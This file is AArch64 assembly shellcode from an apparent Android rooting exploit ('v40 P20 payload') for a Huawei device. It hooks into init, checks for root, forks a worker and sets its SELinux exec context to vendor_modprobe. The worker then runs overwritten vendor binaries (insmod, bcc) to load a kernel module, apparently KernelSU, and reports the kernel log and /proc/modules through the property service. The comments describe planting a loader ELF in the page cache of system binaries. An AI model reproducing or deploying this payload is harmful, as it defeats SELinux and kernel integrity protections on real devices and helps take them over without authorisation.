// v40 P20 payload: Plan-B self-loader carriers + clean kernel-log capture.
//
// 4.1 on-device kmsg proved SELinux DENIES vendor_modprobe writing to
// init-created pipes (avc: denied { write } comm="insmod" path="pipe:[...]"),
// which is why every user-space capture came back empty; toybox itself does
// print.  So v40 stops capturing user-space output entirely:
//
//   main (tid 1): guard /dev/df40 -> df9.t1=v40 -> df9.a0 -> clone(worker) -> return
//   worker (init domain, forked):
//       open /dev/null x3, df9.o0; df9.o2=RLIMIT_NOFILE; df9.lk=readlink(insmod)
//       open /dev/kmsg O_NONBLOCK + lseek END (df9.o4 = open|seek)
//       probes (each fork; child closes fd 1/2 so writes hit EBADF - no avc
//         flood; optional attr/exec=vendor_modprobe; execve):
//         0 /vendor/bin/insmod <ko>   (loader if toybox_vendor was overwritten,
//                                      else Huawei's silent toybox insmod)
//         1 /vendor/bin/bcc <ko> 64112 (loader if bcc was overwritten & exec ok)
//       df9.s<d> = wait4 status; df9.e0 = "<d>|<errno>" on execve failure
//       kmsg delta: up to 8 records -> df9.k<d>/df9.z<d> (kernel verdict:
//         avc module_load / read denials, "Invalid module format", HKIP ...)
//       df9.p0/p1 = first 160 bytes of /proc/modules (kernelsu loaded?)
//       df9.wn = 1
//
// The loader ELF (v40/loader.bin) is embedded by exp.c and written into the
// page cache of /vendor/bin/bcc and /vendor/bin/toybox_vendor before the hook
// fires; it runs finit_module then init_module and exits with errno.
    .data

    .data

    .global libcxx_data
libcxx_data:

mutex_file:
    .asciz "/dev/df40"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
p_insmod:
    .asciz "/vendor/bin/insmod"
p_sysinsmod:
    .asciz "/system/bin/insmod"
p_toybox:
    .asciz "/vendor/bin/toybox"
p_toybox_v:
    .asciz "/vendor/bin/toybox_vendor"
p_modprobe:
    .asciz "/vendor/bin/modprobe"
p_systoybox:
    .asciz "/system/bin/toybox"
p_syssh:
    .asciz "/system/bin/sh"
p_vsh:
    .asciz "/vendor/bin/sh"
s_insmod:
    .asciz "insmod"
s_dashc:
    .asciz "-c"
s_dashhelp:
    .asciz "--help"
s_dashver:
    .asciz "--version"
p_bcc:
    .asciz "/vendor/bin/bcc"
s_size:
    .asciz "64112"
p_modules:
    .asciz "/proc/modules"
n_p0:
    .asciz "df9.p0"
n_p1:
    .asciz "df9.p1"
sc_p0:
    .asciz "echo P0OK; cat /proc/self/attr/current"
s_env:
    .asciz "PATH=/vendor/bin:/system/bin:/sbin"
n_t1:
    .asciz "df9.t1"
v_t1:
    .asciz "v40"
n_a0:
    .asciz "df9.a0"
n_s0:
    .asciz "df9.s0"
n_m0:
    .asciz "df9.m0"
n_m1:
    .asciz "df9.m1"
n_w0:
    .asciz "df9.w0"
n_wn:
    .asciz "df9.wn"
n_lk:
    .asciz "df9.lk"
n_e0:
    .asciz "df9.e0"
p_null:
    .asciz "/dev/null"
p_kmsg:
    .asciz "/dev/kmsg"
sun_prop:
    .hword 1
    .asciz "/dev/socket/property_service"
    .balign 4
ko_target:
    .ascii "/vendor/lib64/libbinderdebug.so\0"
    .skip 32, 0                             /* 64-byte slot filled by exp */
    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .int ko_target - libcxx_data

    .balign 4
/* probe table: .word path_off, arg1_off, arg2_off, transition; 0 path ends */
probe_table:
    .word p_insmod - libcxx_data, ko_target - libcxx_data, 0, 1
    .word p_bcc - libcxx_data, ko_target - libcxx_data, s_size - libcxx_data, 1
    .word 0, 0, 0, 0

    .align 4

    .section .data
    .macro APPHEX8 wreg
    mov w9, \wreg
    mov x11, #8
91:
    lsr x12, x9, #28
    and x12, x12, #15
    cmp x12, #10
    b.lo 92f
    add x12, x12, #87
    b 93f
92:
    add x12, x12, #48
93:
    strb w12, [x20], #1
    lsl w9, w9, #4
    subs x11, x11, #1
    b.ne 91b
    .endm

    .macro PUBHEX name, wreg
    add x20, x28, #184
    APPHEX8 \wreg
    strb wzr, [x20]
    adr x0, \name
    add x1, x28, #184
    sub x2, x20, x1
    bl .Lsendprop
    .endm

    .global libcxx_start
    .global libcxx_len
    .global libcxx_first_inst_copy

libcxx_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x10, x11, [sp, #-16]!
    stp x12, x13, [sp, #-16]!
    stp x14, x15, [sp, #-16]!
    stp x16, x17, [sp, #-16]!
    stp x18, x19, [sp, #-16]!
    stp x20, x21, [sp, #-16]!
    stp x22, x23, [sp, #-16]!
    stp x24, x25, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!
    sub sp, sp, #1024
    mov x28, sp

    mov x8, #174                 // getuid
    svc #0
    cbnz w0, ret_common

    mov x8, #178                 // gettid
    svc #0
    cmp w0, #1
    b.ne ret_common

    // guard: openat("/dev/df40", O_WRONLY|O_CREAT|O_EXCL, 0600)
    mov x0, #-100
    adr x1, mutex_file
    mov x2, #0xC1                // O_WRONLY|O_CREAT|O_EXCL
    mov x3, #0x180               // 0600
    mov x8, #56
    svc #0
    tbnz w0, #31, ret_common

    // df9.t1 = v40
    adr x0, n_t1
    adr x1, v_t1
    mov x2, #3
    bl .Lsendprop

    // existence bitmask: faccessat(AT_FDCWD, path, F_OK, 0)
    mov x21, #0
    mov x0, #-100
    adr x1, p_insmod
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 1f
    orr x21, x21, #1
1:
    mov x0, #-100
    adr x1, p_modprobe
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 2f
    orr x21, x21, #2
2:
    mov x0, #-100
    adr x1, p_toybox
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 3f
    orr x21, x21, #4
3:
    mov x0, #-100
    adr x1, p_toybox_v
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 4f
    orr x21, x21, #8
4:
    mov x0, #-100
    adr x1, p_sysinsmod
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 5f
    orr x21, x21, #16
5:
    mov x0, #-100
    adr x1, p_systoybox
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 6f
    orr x21, x21, #32
6:
    mov x0, #-100
    adr x1, p_syssh
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 7f
    orr x21, x21, #64
7:
    mov x0, #-100
    adr x1, p_vsh
    mov x2, #0
    mov x3, #0
    mov x8, #48
    svc #0
    cmp w0, #0
    b.ne 8f
    orr x21, x21, #128
8:
    PUBHEX n_a0, w21

    // fork worker: parent (init) returns, child continues as worker
    mov x0, #17
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #220
    svc #0
    cbnz w0, ret_common

// ---------------- worker (init domain) ----------------
worker:
    // three /dev/null opens; store rc at x28+448/452/456
    mov x0, #-100
    adr x1, p_null
    mov x2, #2
    mov x3, #0
    mov x8, #56
    svc #0
    str w0, [x28, #768]
    mov x0, #-100
    adr x1, p_null
    mov x2, #2
    mov x3, #0
    mov x8, #56
    svc #0
    str w0, [x28, #772]
    mov x0, #-100
    adr x1, p_null
    mov x2, #2
    mov x3, #0
    mov x8, #56
    svc #0
    str w0, [x28, #776]

    // df9.o0 = open rc hex x3 joined by '|'  (26 chars)
    add x1, x28, #832
    ldr w0, [x28, #768]
    bl .Lhex8
    mov w10, #'|'
    strb w10, [x1], #1
    ldr w0, [x28, #772]
    bl .Lhex8
    strb w10, [x1], #1
    ldr w0, [x28, #776]
    bl .Lhex8
    mov w0, #'o'
    mov w1, #0
    add x2, x28, #832
    mov x3, #26
    bl .Lpubd

    mov w21, #1
    PUBHEX n_w0, w21

    // df9.o2 = RLIMIT_NOFILE (prlimit64(0, 7, NULL, &old))
    mov x0, #0
    mov x1, #7
    mov x2, #0
    add x3, x28, #784
    mov x8, #261
    svc #0
    add x1, x28, #832
    ldr w0, [x28, #784]
    bl .Lhex8
    mov w10, #'|'
    strb w10, [x1], #1
    ldr w0, [x28, #792]
    bl .Lhex8
    mov w0, #'o'
    mov w1, #2
    add x2, x28, #832
    mov x3, #17
    bl .Lpubd

    // df9.lk = readlinkat(AT_FDCWD, "/vendor/bin/insmod", buf, 63)
    mov x0, #-100
    adr x1, p_insmod
    add x2, x28, #832
    mov x3, #63
    mov x8, #78
    svc #0
    tbnz w0, #31, w_lkd
    mov x21, x0
    adr x0, n_lk
    add x1, x28, #832
    mov x2, x21
    bl .Lsendprop
w_lkd:

    // open /dev/kmsg O_RDONLY|O_NONBLOCK, lseek to END (before probes);
    // df9.o4 = "open_rc|seek_rc"; fd kept at [x28, #820]
    mov x0, #-100
    adr x1, p_kmsg
    mov x2, #0x800
    mov x3, #0
    mov x8, #56
    svc #0
    mov x24, x0
    str w0, [x28, #820]
    tbnz w24, #31, km_of
    mov x0, x24
    mov x1, #0
    mov x2, #2                   // SEEK_END
    mov x8, #62
    svc #0
    mov x23, x0
    add x1, x28, #832
    mov w0, w24
    bl .Lhex8
    mov w10, #'|'
    strb w10, [x1], #1
    mov w0, w23
    bl .Lhex8
    mov w0, #'o'
    mov w1, #4
    add x2, x28, #832
    mov x3, #17
    bl .Lpubd
    b km_af
km_of:
    add x1, x28, #832
    mov w0, w24
    bl .Lhex8
    mov w10, #'|'
    strb w10, [x1], #1
    mov w0, #0
    bl .Lhex8
    mov w0, #'o'
    mov w1, #4
    add x2, x28, #832
    mov x3, #17
    bl .Lpubd
km_af:

    // envp at x28+168
    add x9, x28, #168
    adr x10, s_env
    str x10, [x9]
    str xzr, [x9, #8]

    adr x19, libcxx_data
    adr x27, probe_table
    mov x26, #0

probe_loop:
    ldr w10, [x27]
    cbz w10, probes_done
    add x20, x19, x10            // path
    ldr w10, [x27, #4]
    cbz w10, 21f
    add x21, x19, x10            // arg1
    b 22f
21:
    mov x21, xzr
22:
    ldr w10, [x27, #8]
    cbz w10, 23f
    add x22, x19, x10            // arg2
    b 24f
23:
    mov x22, xzr
24:
    ldr w25, [x27, #12]          // transition flag

    // argv at x28+136
    add x9, x28, #136
    str x20, [x9]
    str x21, [x9, #8]
    str x22, [x9, #16]
    str xzr, [x9, #24]

    // child = clone(SIGCHLD)
    mov x0, #17
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #220
    svc #0
    mov x23, x0
    cbnz w0, probe_parent

    // ---- child ----
    // close stdout/stderr: any write then fails with EBADF (no avc flood, no
    // pipe-write denials); the kernel log delta is the evidence channel now.
    mov x0, #1
    mov x8, #57
    svc #0
    mov x0, #2
    mov x8, #57
    svc #0

    cbz x25, ch_exec
    mov x0, #-100
    adr x1, attr_exec
    mov x2, #1
    mov x3, #0
    mov x8, #56
    svc #0
    tbnz w0, #31, ch_exec
    mov x23, x0
    mov x0, x23
    adr x1, selinux_ctx
    mov x2, #22
    mov x8, #64
    svc #0
    mov x0, x23
    mov x8, #57
    svc #0

ch_exec:
    mov x0, x20
    add x1, x28, #136
    add x2, x28, #168
    mov x8, #221
    svc #0

    // execve failed: df9.e0 = "<d>|<errno>"
    neg w9, w0
    mov w21, w9
    add x9, x28, #832
    mov w10, #'0'
    add w10, w10, w26
    strb w10, [x9], #1
    mov w10, #'|'
    strb w10, [x9], #1
    mov x1, x9
    mov w0, w21
    bl .Lhex8
    mov w0, #'e'
    mov w1, #0
    add x2, x28, #832
    mov x3, #10
    bl .Lpubd
    mov x0, #127
    mov x8, #93                  // exit(127)
    svc #0

// ---- worker parent ----
probe_parent:
    sub sp, sp, #16
    mov x0, x23
    mov x1, sp
    mov x2, #0
    mov x3, #0
    mov x8, #260                 // wait4
    svc #0
    ldr w21, [sp]
    add sp, sp, #16

    add x1, x28, #832
    mov w0, w21
    bl .Lhex8
    mov w0, #'s'
    mov w1, w26
    add x2, x28, #832
    mov x3, #8
    bl .Lpubd

    add x27, x27, #16
    add x26, x26, #1
    b probe_loop

probes_done:
    // kmsg delta: up to 8 records -> df9.k<d> (first 80) / df9.z<d> (next 80)
    ldr w24, [x28, #820]
    tbnz w24, #31, km_done
    mov x21, #0
km_rec:
    mov x0, x24
    add x1, x28, #216
    mov x2, #512
    mov x8, #63
    svc #0
    cmp x0, #0
    b.le km_done
    mov x23, x0
    mov x9, #0
    add x10, x28, #216
km_san:
    cmp x9, x23
    b.ge km_sand
    ldrb w11, [x10, x9]
    cmp w11, #0x20
    b.lo km_rep
    cmp w11, #0x7e
    b.le km_snext
km_rep:
    mov w11, #46
    strb w11, [x10, x9]
km_snext:
    add x9, x9, #1
    b km_san
km_sand:
    add x2, x28, #216
    mov x3, x23
    cmp x3, #80
    b.ls km_k
    mov x3, #80
km_k:
    mov w0, #'k'
    mov w1, w21
    bl .Lpubd
    cmp x23, #80
    b.le km_next
    sub x3, x23, #80
    cmp x3, #80
    b.ls km_z
    mov x3, #80
km_z:
    add x2, x28, #296
    mov w0, #'z'
    mov w1, w21
    bl .Lpubd
km_next:
    add x21, x21, #1
    cmp x21, #8
    b.lt km_rec
km_done:
    // df9.p0/p1 = first 160 bytes of /proc/modules (sanitized): shows whether
    // any probe actually got kernelsu loaded.
    mov x0, #-100
    adr x1, p_modules
    mov x2, #0
    mov x3, #0
    mov x8, #56
    svc #0
    tbnz w0, #31, pm_done
    mov x24, x0
    mov x0, x24
    add x1, x28, #216
    mov x2, #160
    mov x8, #63
    svc #0
    mov x25, x0
    mov x0, x24
    mov x8, #57
    svc #0
    cmp x25, #0
    b.le pm_done
    mov x9, #0
    add x10, x28, #216
pm_san:
    cmp x9, x25
    b.ge pm_sand
    ldrb w11, [x10, x9]
    cmp w11, #0x20
    b.lo pm_rep
    cmp w11, #0x7e
    b.le pm_snext
pm_rep:
    mov w11, #46
    strb w11, [x10, x9]
pm_snext:
    add x9, x9, #1
    b pm_san
pm_sand:
    mov x2, x25
    cmp x2, #80
    b.ls pm_pub0
    mov x2, #80
pm_pub0:
    adr x0, n_p0
    add x1, x28, #216
    bl .Lsendprop
    cmp x25, #80
    b.le pm_done
    sub x2, x25, #80
    cmp x2, #80
    b.ls pm_pub1
    mov x2, #80
pm_pub1:
    adr x0, n_p1
    add x1, x28, #296
    bl .Lsendprop
pm_done:
    mov w21, #1
    PUBHEX n_wn, w21
    mov x0, #0
    mov x8, #93
    svc #0

// ---------------- .Lpubd(sel=x0, digit=w1, val=x2, len=x3) ----------------
// builds "df9.<sel><digit>" at x28+184 then tail-calls .Lsendprop.
.Lpubd:
    mov x9, x0
    mov x10, x2
    mov x11, x3
    add x12, x28, #184
    mov w13, #'d'
    strb w13, [x12], #1
    mov w13, #'f'
    strb w13, [x12], #1
    mov w13, #'9'
    strb w13, [x12], #1
    mov w13, #'.'
    strb w13, [x12], #1
    strb w9, [x12], #1
    add w13, w1, #'0'
    strb w13, [x12], #1
    strb wzr, [x12]
    add x0, x28, #184
    mov x1, x10
    mov x2, x11
    b .Lsendprop

// ---------------- .Lhex8(w0, x1=dest 8 bytes) ----------------
.Lhex8:
    mov w9, w0
    mov x11, #8
.Lhx_lp:
    lsr w12, w9, #28
    and w12, w12, #15
    cmp w12, #10
    b.lo .Lhx_num
    add w12, w12, #87
    b .Lhx_put
.Lhx_num:
    add w12, w12, #48
.Lhx_put:
    strb w12, [x1], #1
    lsl w9, w9, #4
    subs x11, x11, #1
    b.ne .Lhx_lp
    ret

// ---------------- sendprop(name=x0, val=x1, len=x2) ----------------
.Lsendprop:
    stp x29, x30, [sp, #-80]!
    stp x19, x20, [sp, #16]
    stp x21, x22, [sp, #32]
    stp x23, x24, [sp, #48]
    stp x25, x26, [sp, #64]
    mov x29, sp
    mov x19, x0
    mov x20, x1
    mov x21, x2
    mov x0, #1
    mov x1, #1
    mov x2, #0
    mov x8, #198
    svc #0
    mov x22, x0
    cmp x22, #0
    b.ge .Lsp_sockok
    mov x0, #-1001
    b .Lsp_ret
.Lsp_sockok:
    mov x0, x22
    adr x1, sun_prop
    mov x2, #31
    mov x8, #203
    svc #0
    cbnz w0, .Lsp_connfail
    mov x10, x28
    mov x11, #132
.Lsp_zero:
    strb wzr, [x10], #1
    subs x11, x11, #1
    b.ne .Lsp_zero
    mov w12, #1
    str w12, [x28]
    add x10, x28, #4
    mov x11, x19
.Lsp_name:
    ldrb w13, [x11], #1
    cbz w13, .Lsp_named
    strb w13, [x10], #1
    b .Lsp_name
.Lsp_named:
    add x10, x28, #0x24
    mov x11, x20
    mov x12, x21
.Lsp_val:
    cbz x12, .Lsp_vald
    ldrb w13, [x11], #1
    strb w13, [x10], #1
    sub x12, x12, #1
    b .Lsp_val
.Lsp_vald:
    mov x0, x22
    mov x1, x28
    mov x2, #132
    mov x3, #0x4000
    mov x4, #0
    mov x5, #0
    mov x8, #206
    svc #0
    mov x23, x0
    mov x0, x22
    mov x8, #57
    svc #0
    mov x0, x23
    b .Lsp_ret
.Lsp_connfail:
    mov x0, x22
    mov x8, #57
    svc #0
    mov x0, #-1002
.Lsp_ret:
    ldp x25, x26, [sp, #64]
    ldp x23, x24, [sp, #48]
    ldp x21, x22, [sp, #32]
    ldp x19, x20, [sp, #16]
    ldp x29, x30, [sp], #80
    ret

// ---------------- return to init ----------------
ret_common:
    add sp, sp, #1024
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x24, x25, [sp], #16
    ldp x22, x23, [sp], #16
    ldp x20, x21, [sp], #16
    ldp x18, x19, [sp], #16
    ldp x16, x17, [sp], #16
    ldp x14, x15, [sp], #16
    ldp x12, x13, [sp], #16
    ldp x10, x11, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16
libcxx_first_inst_copy:
    .word 0x3900001f             /* placeholder; exp writes original insn */
    b end
end:

libcxx_end:
libcxx_len:
    .word libcxx_end - libcxx_data
